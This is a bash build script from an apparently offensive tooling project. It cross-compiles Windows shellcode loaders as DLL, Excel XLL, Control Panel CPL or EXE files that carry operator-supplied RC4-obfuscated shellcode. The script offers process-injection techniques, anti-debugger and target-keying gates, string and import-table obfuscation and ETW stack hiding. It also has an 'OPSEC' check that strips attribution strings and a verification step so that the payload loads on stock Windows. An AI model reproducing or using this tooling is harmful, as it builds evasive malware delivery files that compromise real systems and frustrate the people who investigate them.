#!/usr/bin/env bash
#
# build.sh — build the in-tree shellcode loader (DLL / XLL / CPL) via mingw.
#
# BUILD-HOST ONLY. Like loader/nim and payloads/tlscapture, this is NEVER part of
# `go build ./rascal`. The controller driver (controller/buildengine.go,
# runShellcodeLoader) packs the operator's BYO shellcode with pkg/loaderpack and
# invokes this script; it is also runnable standalone for testing.
#
# Toolchain (build-host only — the target needs neither):
#   - nim        (brew install nim)
#   - mingw-w64  (brew install mingw-w64)   for the windows x64 target
#
# HONESTY: this build host (darwin/arm64) cannot run a Windows PE and Wine is
# unavailable, so the artifact is COMPILE-/EXPORT-verified here, NOT detonated.
# The keying gates' semantics are ported 1:1 from pkg/evasion (e2e-verified);
# the injection primitives are compile-/symbol-verified. RC4 is OBFUSCATION, not
# confidentiality. BYO shellcode only. See README.md.
#
# Usage:
#   ./build.sh --embed BLOB --format dll|xll|cpl|exe --technique T [options] --out PATH
#   ./build.sh host                 # host decode-path smoke build (no Windows)
#   ./build.sh selftest             # delegate to selftest.py (stubbed toolchain)
#
# Technique T ∈ local_mapping | hijack_thread | remote_thread | remote_mapping |
#               early_cascade | pool_direct | callback_enum
#
# Options:
#   --rc4key STR          loader RC4 key (must match the packer; default project key)
#   --disguise raw|txt|json   disguise of the embedded blob (default raw)
#   --proc-name PATH      remote injection target for the remote techniques
#   --proxy-load          route pool_direct's RX flip through the clean-stack
#                         thread-pool jmp-trampoline (ETW-TI stack hiding)
#   --proxy-callback M!F  proxied protect thunk for --proxy-load
#                         (default kernel32!VirtualProtect; E1)
#   --callback-wait-ms N  callback_enum: how long run() waits on the enumeration
#                         thread; digits only, 0..4294967295 (refused, never
#                         wrapped). Unset uses inject.nim's callbackWaitMs, the
#                         sole authority. For the exe format N is the payload's
#                         MAX LIFETIME, not a stall; 0 there means no run at all
#   --gate-domain         require AD/enterprise domain join
#   --gate-tpm            require a TPM (vTPM satisfies it — honest)
#   --gate-min-ram N      require >= N MB RAM
#   --gate-min-cpus N     require >= N logical CPUs
#   --gate-debugged       abort if a debugger/tracer is attached
#   --gate-hostname NAME  require this short hostname (case-insensitive)
#   --gate-username NAME  require this username (case-insensitive)
#   --strobf              compile-time string obfuscation (loader/nim/strobf)
#   --camouflage          IAT camouflage (loader/nim/camouflage)
#
set -euo pipefail
cd "$(dirname "$0")"

# Attribution + external-tool markers that must NEVER survive into the artifact.
# The neutral runtime symbols (xlAutoOpen/CPlApplet/DllRegisterServer) and the
# generic rc4 key domain are intentionally present and not matched here.
ATTRIB='raccoons-den|raccoon|Raccoon|BenjiTrapp|Benji|zigstrike|ZigStrike|internal/sync-mesh|RD_'

NIMFLAGS="--hints:off --warnings:off -d:release --opt:size"
VALID_TECH="local_mapping hijack_thread remote_thread remote_mapping early_cascade pool_direct callback_enum"
VALID_FMT="dll xll cpl exe"

die() { echo "!! $*" >&2; exit 2; }

opsec_gate() {
  local out="$1"
  if strings -a "$out" | grep -Eiq "$ATTRIB"; then
    echo "!!! OPSEC FAIL: attribution/external-tool string found in $out" >&2
    strings -a "$out" | grep -Ei "$ATTRIB" | sort -u >&2
    rm -f "$out"
    exit 1
  fi
  local sum
  sum="$( (sha256sum "$out" 2>/dev/null || shasum -a 256 "$out") | awk '{print $1}')"
  echo "[+] $out  ($(wc -c <"$out") bytes)  sha256=$sum"
  echo "[+] OPSEC self-check passed (no attribution / external-tool strings)"
}

do_host() {
  echo "[*] Host decode-path smoke build (execution is windows-only)"
  nim c $NIMFLAGS -o:sc_host entry.nim
  echo "    -> $(pwd)/sc_host"
}

do_build() {
  local EMBED="" FORMAT="dll" TECH="local_mapping" OUT=""
  local RC4KEY="" DISGUISE="raw" PROCNAME="" PROXYCB="" CBWAITMS=""
  local -a GATES=()
  local STROBF=0 CAMO=0 PROXYLOAD=0

  while [[ $# -gt 0 ]]; do
    case "$1" in
      --embed)        EMBED="$2"; shift 2 ;;
      --format)       FORMAT="$2"; shift 2 ;;
      --technique)    TECH="$2"; shift 2 ;;
      --out)          OUT="$2"; shift 2 ;;
      --rc4key)       RC4KEY="$2"; shift 2 ;;
      --disguise)     DISGUISE="$2"; shift 2 ;;
      --proc-name)    PROCNAME="$2"; shift 2 ;;
      --proxy-load)   PROXYLOAD=1; shift ;;
      --proxy-callback) PROXYCB="$2"; shift 2 ;;
      --callback-wait-ms) CBWAITMS="$2"; shift 2 ;;
      --gate-domain)  GATES+=("-d:gateDomainJoined"); shift ;;
      --gate-tpm)     GATES+=("-d:gateTpm"); shift ;;
      --gate-min-ram)  GATES+=("-d:gateMinRamMb:$2"); shift 2 ;;
      --gate-min-cpus) GATES+=("-d:gateMinCpus:$2"); shift 2 ;;
      --gate-debugged) GATES+=("-d:gateAbortIfDebugged"); shift ;;
      --gate-hostname) GATES+=("-d:gateHostname:$2"); shift 2 ;;
      --gate-username) GATES+=("-d:gateUsername:$2"); shift 2 ;;
      --strobf)       STROBF=1; shift ;;
      --camouflage)   CAMO=1; shift ;;
      *) die "unknown flag: $1" ;;
    esac
  done

  [[ -n "$EMBED" ]] || die "--embed <blob> is required"
  [[ -f "$EMBED" ]] || die "--embed file not found: $EMBED"
  [[ " $VALID_FMT " == *" $FORMAT "* ]] || die "bad --format '$FORMAT' (want: $VALID_FMT)"
  [[ " $VALID_TECH " == *" $TECH "* ]] || die "bad --technique '$TECH' (want: $VALID_TECH)"

  # --callback-wait-ms is an operator-supplied number that ends up as the uint32
  # argument of WaitForSingleObject, so it is RANGE-CHECKED here rather than
  # wrapped silently. MEASURED on this host by reading the immediate back out of
  # the disassembly: without this check `-1` compiled to 0xFFFFFFFF = INFINITE
  # — the house blocking policy this technique was specified NOT to use, reached
  # by typing a value that reads as invalid — and `99999999999` compiled to
  # 0x4876E7FF, about 14.1 days. A non-numeric value already failed loudly in
  # the Nim compiler (`abc` → inject.nim(66,3)); an out-of-range number was the
  # case that built and meant something else.
  if [[ -n "$CBWAITMS" ]]; then
    [[ "$CBWAITMS" =~ ^[0-9]+$ ]] || die "bad --callback-wait-ms '$CBWAITMS' (want digits only, 0..4294967295 — it is passed to WaitForSingleObject as a uint32)"
    # Strip leading zeros before comparing: bash arithmetic would read 010 as
    # octal, and a digit string longer than the range cannot be fed to (( )).
    local cbn="$CBWAITMS"
    while [[ ${#cbn} -gt 1 && "$cbn" == 0* ]]; do cbn="${cbn#0}"; done
    if (( ${#cbn} > 10 )) || (( cbn > 4294967295 )); then
      die "--callback-wait-ms '$CBWAITMS' is out of range (0..4294967295 ms): WaitForSingleObject takes a uint32, so a larger value would WRAP into an unrelated timeout instead of failing"
    fi
  fi

  [[ -n "$OUT" ]] || OUT="$(pwd)/loader.$FORMAT"

  local MINGW="${MINGW_GCC:-x86_64-w64-mingw32-gcc}"
  command -v "$MINGW" >/dev/null 2>&1 || die "$MINGW not found (brew install mingw-w64)"

  local -a DEFS=(
    "-d:format:$FORMAT"
    "-d:technique:$TECH"
    "-d:embed:$EMBED"
    "-d:disguiseHint:$DISGUISE"
  )
  [[ -n "$RC4KEY" ]]   && DEFS+=("-d:rc4key:$RC4KEY")
  [[ -n "$PROCNAME" ]] && DEFS+=("-d:procName:$PROCNAME")
  [[ $CAMO -eq 1 ]]    && DEFS+=("-d:camouflage")
  # Unset means "use inject.nim's callbackWaitMs default (5000)" — the Nim const
  # is the single authority for the default, so this script never restates it.
  [[ -n "$CBWAITMS" ]] && DEFS+=("-d:callbackWaitMs:$CBWAITMS")

  # Clean-stack proxy (ETW-TI). Only pool_direct consumes the RX-flip proxy; warn
  # (don't fail) if requested with another technique so the operator understands
  # it is a no-op there. --proxy-callback implies --proxy-load.
  [[ -n "$PROXYCB" ]] && PROXYLOAD=1
  if [[ $PROXYLOAD -eq 1 ]]; then
    DEFS+=("-d:proxyLoad")
    [[ -n "$PROXYCB" ]] && DEFS+=("-d:proxyCallback:$PROXYCB")
    if [[ "$TECH" != "pool_direct" ]]; then
      echo "[!] --proxy-load affects only the pool_direct RX flip; it is a no-op with technique='$TECH'" >&2
    fi
  fi

  # callback_enum's bounded wait is what keeps the enumeration thread's work
  # observable. WARN, don't refuse (docs/wiki/OpSec-and-Honesty-Contract.md:5-19):
  # the operator may genuinely want a detached thread in a library format, where
  # the HOST keeps the process alive after run() returns. For the exe format
  # nothing else does — the EXE's whole lifetime IS run() returning
  # (entry.nim:81-92) — so the wait is not a stall there but the payload's
  # maximum lifetime, and both ends of it need saying: 0 means the process exits
  # before kernel32 has called the payload at all, and any finite wait means the
  # payload is killed when it expires. `^0+$` and not `== "0"`: `00` is the same
  # artefact as `0` and used to slip past this warning silently, which is the
  # one failure mode whose only symptom on a target is silence.
  if [[ "$TECH" == "callback_enum" && "$FORMAT" == "exe" ]]; then
    if [[ "$CBWAITMS" =~ ^0+$ ]]; then
      echo "[!] --callback-wait-ms $CBWAITMS with technique=callback_enum and format=exe: the process exits as soon as run() returns, BEFORE the enumeration thread has called the payload. The payload will not run. Use a non-zero wait for the exe format." >&2
    else
      local cbbound="$CBWAITMS ms"
      [[ -n "$CBWAITMS" ]] || cbbound="inject.nim's compiled-in callbackWaitMs default (flag unset)"
      echo "[!] technique=callback_enum with format=exe: the wait is NOT a stall here but the payload's MAXIMUM LIFETIME — an EXE's whole lifetime is run() returning (entry.nim:81-92), so the process exits when the wait expires and the payload gets at most $cbbound. local_mapping/pool_direct wait INFINITE and so do not bound it in this format. Size the wait to the payload, or use a library format whose host keeps the process alive." >&2
    fi
  fi
  # Same silent-no-op shape as --proxy-load above: only callback_enum reads it.
  if [[ -n "$CBWAITMS" && "$TECH" != "callback_enum" ]]; then
    echo "[!] --callback-wait-ms applies only to callback_enum; it is a no-op with technique='$TECH'" >&2
  fi

  # Force string obfuscation whenever a target-lock value is baked, so the
  # operator's hostname/username/proc-path never sit in cleartext `strings` and
  # tip off an analyst who recovers the artifact (obf() wraps them in gates.nim /
  # inject.nim). Harmless if also requested explicitly.
  if [[ -n "$PROCNAME" ]] || printf '%s\n' "${GATES[@]+"${GATES[@]}"}" | grep -q 'gateHostname\|gateUsername'; then
    STROBF=1
  fi
  [[ $STROBF -eq 1 ]]  && DEFS+=("-d:strobf")

  echo "[*] Windows x64 $FORMAT loader (technique=$TECH; compile/export-verified here)"
  rm -f "$OUT"
  # --app:lib for the three library formats. For the EXE, NOT --app:gui:
  # MEASURED on this host, `nim c --app:gui` on macOS runs Nim's Mac app-bundle
  # path even when cross-compiling to Windows — it printed "Created Mac app
  # bundle: loader.app", IGNORED -o entirely, and exited 0. The build looked
  # successful and produced no .exe at all.
  #
  # The default (console) app mode is used instead, with the Windows subsystem
  # set at link time so no console window appears when the file is
  # double-clicked. That is a linker flag, which mingw honours and Nim does not
  # reinterpret.
  local APPMODE="--app:lib"
  local SUBSYS=()
  if [[ "$FORMAT" == "exe" ]]; then
    APPMODE="--app:console"
    SUBSYS=(--passL:-Wl,--subsystem,windows)
  fi
  nim c $NIMFLAGS \
    $APPMODE ${SUBSYS[@]+"${SUBSYS[@]}"} --cpu:amd64 --os:windows -d:mingw \
    --cc:gcc --gcc.exe:"$MINGW" --gcc.linkerexe:"$MINGW" \
    -d:strip --passL:-s --passL:-static-libgcc \
    "${DEFS[@]}" ${GATES[@]+"${GATES[@]}"} \
    -o:"$OUT" entry.nim
  file "$OUT" || true

  # IMPORT-SURFACE VERIFICATION. The export check below was here from the start;
  # nothing ever looked at the IMPORTS, and that is how every dll/xll/cpl this
  # script produced imported libgcc_s_seh-1.dll — a mingw runtime library that
  # does not exist on a stock Windows. MEASURED on a real Windows Server 2019
  # host: regsvr32 returned exit code 3 (LoadLibrary failed) and the loader never
  # ran. The export table was perfectly fine the whole time, so "export-verified"
  # was true and useless.
  #
  # --passL:-static-libgcc fixes the cause; this asserts it stays fixed.
  if command -v x86_64-w64-mingw32-objdump >/dev/null 2>&1; then
    local imports
    imports="$(x86_64-w64-mingw32-objdump -p "$OUT" 2>/dev/null | awk '/DLL Name:/{print $3}')"
    local nonsystem
    # Anything that is not KERNEL32, an api-ms-win-* CRT stub, or one of the
    # handful of DLLs present on every Windows install, is a dependency the
    # target has to already have — which it will not.
    nonsystem="$(printf '%s\n' "$imports" | grep -viE '^(KERNEL32|ADVAPI32|USER32|ole32|OLEAUT32|SHELL32|msvcrt|ntdll|WS2_32|CRYPT32|bcrypt|SHLWAPI|api-ms-win-[a-z0-9-]+)\.dll$' || true)"
    if [[ -n "$nonsystem" ]]; then
      echo "    !! $OUT imports libraries that are NOT on a stock Windows:" >&2
      printf '       %s\n' $nonsystem >&2
      echo "       The target would fail to load it (regsvr32 exit 3 / LoadLibrary failure)." >&2
      echo "       Link them statically — e.g. --passL:-static-libgcc." >&2
      die "import verification failed"
    fi
    echo "    [ok] imports only stock Windows libraries"
  else
    echo "    (objdump not available — import surface unverified)"
  fi

  # Export-surface verification (what the host application will actually call).
  local want
  case "$FORMAT" in
    xll) want="xlAutoOpen" ;;
    cpl) want="CPlApplet" ;;
    dll) want="DllRegisterServer" ;;
    # An EXE exports nothing — there is no host application to call into it. What
    # IS verifiable is that it is a PE EXECUTABLE IMAGE and not a library, which
    # is asserted separately below.
    exe) want="" ;;
  esac
  if [[ -z "$want" ]]; then
    # EXE: assert the PE characteristics say executable image, not DLL. Without
    # this, an --app:lib slip would produce a .exe that Windows refuses to run and
    # the only symptom on the target would be silence.
    if command -v x86_64-w64-mingw32-objdump >/dev/null 2>&1; then
      local hdr; hdr="$(x86_64-w64-mingw32-objdump -f "$OUT" 2>/dev/null || true)"
      if grep -qw "DLL" <<<"$hdr"; then
        echo "    !! $OUT has the DLL characteristic set — it is a library, not an executable" >&2
        die "exe verification failed"
      fi
      if ! grep -qE "EXEC_P" <<<"$hdr"; then
        echo "    !! $OUT does not look like a PE executable image" >&2
        echo "$hdr" >&2
        die "exe verification failed"
      fi
      echo "    [ok] PE executable image, no DLL characteristic"
    else
      echo "    (objdump not available — PE characteristics unverified)"
    fi
  elif command -v x86_64-w64-mingw32-objdump >/dev/null 2>&1; then
    # Capture first: `grep -q` would close the pipe early, objdump takes SIGPIPE,
    # and `set -o pipefail` would then flag a false failure.
    local exports
    exports="$(x86_64-w64-mingw32-objdump -p "$OUT" 2>/dev/null || true)"
    if ! grep -qw "$want" <<<"$exports"; then
      echo "    !! export '$want' not found in $OUT export table" >&2
      sed -n '/Export/,/^$/p' <<<"$exports" >&2 || true
      die "export verification failed"
    fi
    echo "    export '$want' present"
  fi

  opsec_gate "$OUT"
}

CMD="${1:-}"
case "$CMD" in
  host)     do_host ;;
  selftest) shift; exec python3 selftest.py "$@" ;;
  "")       die "nothing to do — see usage at the top of $0" ;;
  *)        do_build "$@" ;;
esac
echo "[✓] done"
